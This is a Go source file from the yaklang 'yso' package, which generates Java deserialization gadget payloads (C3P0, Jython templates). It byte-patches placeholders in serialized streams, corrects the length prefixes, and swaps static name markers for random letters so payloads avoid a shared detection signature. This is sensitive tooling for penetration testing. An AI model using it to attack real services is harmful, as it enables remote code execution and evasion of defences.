package yso

import (
	"bytes"
	crand "crypto/rand"
	"fmt"

	"github.com/yaklang/yaklang/common/utils"
	"github.com/yaklang/yaklang/common/yserx"
)

// javaSerialMagic 是 Java 序列化流的 4 字节魔数。
// yserx 在序列化时会自动补齐，因此 rawJavaObject 内部保存的是去掉魔数后的流。
var javaSerialMagic = []byte{0xac, 0xed, 0x00, 0x05}

// rawJavaObject 承载“无法用 yserx 解析、但已按字节替换占位符”的模板流。
//
// 背景：部分 gadget 的 writeObject 数据里带 TC_BLOCKDATA（0x77）或其它
// yserx 暂不支持的片段（典型如 C3P0），解析会失败。这些模板本身是合法的
// Java 序列化流，占位符位于 TC_STRING 中，只需要按字节替换并同步修正长度前缀。
type rawJavaObject struct {
	stream []byte
}

func (r *rawJavaObject) Marshal(*yserx.MarshalContext) []byte { return r.stream }

// patchTCStringPlaceholder 在模板字节中定位被 TC_STRING 包裹的占位符，
// 替换内容并同步修正 u2 长度前缀。
func patchTCStringPlaceholder(tpl []byte, placeholder string, value []byte) ([]byte, error) {
	ph := []byte(placeholder)
	offset := 0
	for {
		idx := bytes.Index(tpl[offset:], ph)
		if idx < 0 {
			return nil, fmt.Errorf("placeholder %s not found", placeholder)
		}
		idx += offset
		offset = idx + 1

		// 向前找最近的 TC_STRING(0x74) 或 class 常量池 CONSTANT_Utf8(0x01)，
		// 且其内容恰好以占位符结尾
		for i := idx - 1; i >= 0; i-- {
			if (tpl[i] != 0x74 && tpl[i] != 0x01) || i+3 > len(tpl) {
				continue
			}
			n := int(tpl[i+1])<<8 | int(tpl[i+2])
			start := i + 3
			if start+n != idx+len(ph) {
				continue
			}
			newLen := n - len(ph) + len(value)
			out := make([]byte, 0, len(tpl)+len(value)-len(ph))
			out = append(out, tpl[:i+1]...)
			out = append(out, byte(newLen>>8), byte(newLen))
			out = append(out, tpl[start:idx]...)
			out = append(out, value...)
			out = append(out, tpl[idx+len(ph):]...)
			return out, nil
		}
	}
}

// generateRawTemplateGadget 按字节替换模板中的占位符，并包装成可 Marshal 的对象。
// 适用于占位符位于 TC_BLOCKDATA 等 yserx 尚不支持片段内的模板（如 Jython、C3P0）。
func generateRawTemplateGadget(gadgetName string, cfg *GadgetConfig, template []byte, params map[string]string, args []*ParamConfig, defaultParam string) (*JavaObject, error) {
	patched, err := patchTemplateRaw(template, params, args, defaultParam)
	if err != nil {
		return nil, utils.Errorf("raw patch failed: %v", err)
	}
	// 把模板里固定的「无意义标记」换成随机字母，或换用调用方指定的值，
	// 避免所有 payload 共用同一个静态特征。标记可能同时出现在 TC_STRING
	// （TemplatesImpl._name）和 class 常量池（类名）里，一并替换。
	if cfg.RandomizeName != "" {
		repl := []byte(params["name"])
		if len(repl) == 0 {
			repl = randomLetters(len(cfg.RandomizeName))
		}
		patched = replaceNameMarkers(patched, cfg.RandomizeName, repl)
	}
	if len(patched) <= len(javaSerialMagic) || !bytes.Equal(patched[:len(javaSerialMagic)], javaSerialMagic) {
		return nil, utils.Errorf("invalid raw template for %s", gadgetName)
	}
	return verboseWrapper(&rawJavaObject{stream: patched[len(javaSerialMagic):]}, AllGadgets[GadgetType(gadgetName)]), nil
}

// replaceNameMarkers 把流中所有形如 <tag> <u2 len> <old> 的标记替换为 new，
// tag 支持 TC_STRING(0x74) 与 class 常量池 CONSTANT_Utf8(0x01)，并同步修正长度前缀。
func replaceNameMarkers(stream []byte, old string, new []byte) []byte {
	ph := []byte(old)
	out := make([]byte, 0, len(stream))
	i := 0
	for {
		idx := bytes.Index(stream[i:], ph)
		if idx < 0 {
			out = append(out, stream[i:]...)
			break
		}
		idx += i
		if idx >= 3 && (stream[idx-3] == 0x74 || stream[idx-3] == 0x01) {
			n := int(stream[idx-2])<<8 | int(stream[idx-1])
			if n == len(ph) {
				out = append(out, stream[i:idx-2]...)
				out = append(out, byte(len(new)>>8), byte(len(new)))
				out = append(out, new...)
				i = idx + len(ph)
				continue
			}
		}
		out = append(out, stream[i:idx+1]...)
		i = idx + 1
	}
	return out
}

// randomLetters 返回 n 个随机小写字母。
func randomLetters(n int) []byte {
	const letters = "abcdefghijklmnopqrstuvwxyz"
	out := make([]byte, n)
	buf := make([]byte, n)
	if _, err := crand.Read(buf); err != nil {
		for i := range out {
			out[i] = letters[i%len(letters)]
		}
		return out
	}
	for i := range out {
		out[i] = letters[int(buf[i])%len(letters)]
	}
	return out
}

// patchTemplateRaw 在 yserx 解析失败时，按字节替换 {{paramN}} 占位符。
func patchTemplateRaw(tpl []byte, params map[string]string, args []*ParamConfig, defaultParam string) ([]byte, error) {
	out := tpl
	for i, arg := range args {
		val, ok := params[string(arg.Name)]
		if !ok || val == "" {
			switch {
			case defaultParam != "" && len(args) == 1:
				val, ok = defaultParam, true
			case arg.DefaultValue != "":
				val, ok = arg.DefaultValue, true
			}
		}
		if !ok {
			return nil, fmt.Errorf("missing param: %s", arg.Name)
		}
		var err error
		out, err = patchTCStringPlaceholder(out, fmt.Sprintf("{{param%d}}", i), []byte(val))
		if err != nil {
			return nil, err
		}
	}
	return out, nil
}
